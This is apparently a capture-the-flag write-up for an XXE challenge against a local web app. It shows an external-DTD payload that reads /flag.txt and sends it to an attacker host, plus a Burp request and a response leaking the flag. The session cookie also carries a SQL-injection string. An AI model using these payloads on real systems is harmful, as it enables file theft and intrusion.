# Writeup

Payload:
```
<?xml version="1.0"?>
<!DOCTYPE root SYSTEM "http://attacker-host/evil.dtd">
<root>&exfil;</root>
```

evil.dtd
```
<!ENTITY % file SYSTEM "file:///flag.txt">
<!ENTITY % exfil "<!ENTITY exfil SYSTEM 'http://attacker-host/?data=%file;'>">
%exfil;
```

Burp Req:
```
POST /search HTTP/1.1
Host: localhost:8088
User-Agent: Mozilla/5.0 (X11; Linux x86_64; rv:128.0) Gecko/20100101 Firefox/128.0
Accept: */*
Accept-Language: en-US,en;q=0.5
Accept-Encoding: gzip, deflate, br
Referer: http://localhost:8088/dashboard
Content-Type: application/xml
Content-Length: 104
Origin: http://localhost:8088
Connection: keep-alive
Cookie: session=eyJsb2dnZWRfaW4iOnRydWUsInVzZXIiOiJhZG1pbicgb3IgMT0xIGxpbWl0IDEgLS0rIn0.aP7ajA.gUOvhu12dMeIGs8SP5btRloNC8k
Sec-Fetch-Dest: empty
Sec-Fetch-Mode: cors
Sec-Fetch-Site: same-origin
Priority: u=0

<?xml version="1.0"?>
<!DOCTYPE root SYSTEM "http://192.168.18.21:8899/evil.dtd">
<root>w</root>
```

Burp Response:
```
HTTP/1.1 500 INTERNAL SERVER ERROR
Server: Werkzeug/3.1.3 Python/3.11.14
Date: Mon, 27 Oct 2025 03:15:20 GMT
Content-Type: text/html; charset=utf-8
Content-Length: 175
Vary: Cookie
Connection: close

Parser error: Invalid URI: http://192.168.18.21:8899/?data=BPJS{XXE_FtW_73aa6c0a04d7482e2f1cca43e94edc3c97c12e47bb460d06d4de5cb54b7b11d7}
, line 3, column 8 (evil.dtd, line 3)
```